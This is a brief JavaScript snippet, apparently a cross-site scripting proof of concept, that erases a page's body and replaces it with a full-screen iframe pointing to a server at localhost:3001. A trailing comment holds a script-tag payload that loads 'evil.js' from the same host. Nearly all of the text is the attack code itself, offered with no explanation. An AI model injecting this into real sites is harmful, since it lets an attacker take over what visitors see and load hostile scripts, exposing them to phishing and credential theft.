document.body.innerHTML = '';

const iframe = document.createElement('iframe');
iframe.src = 'http://localhost:3001';
iframe.style.width = '100%';
iframe.style.height = '100%';
iframe.style.border = 'none';
document.body.appendChild(iframe);

// <script src=http://localhost:3001/evil.js></script>
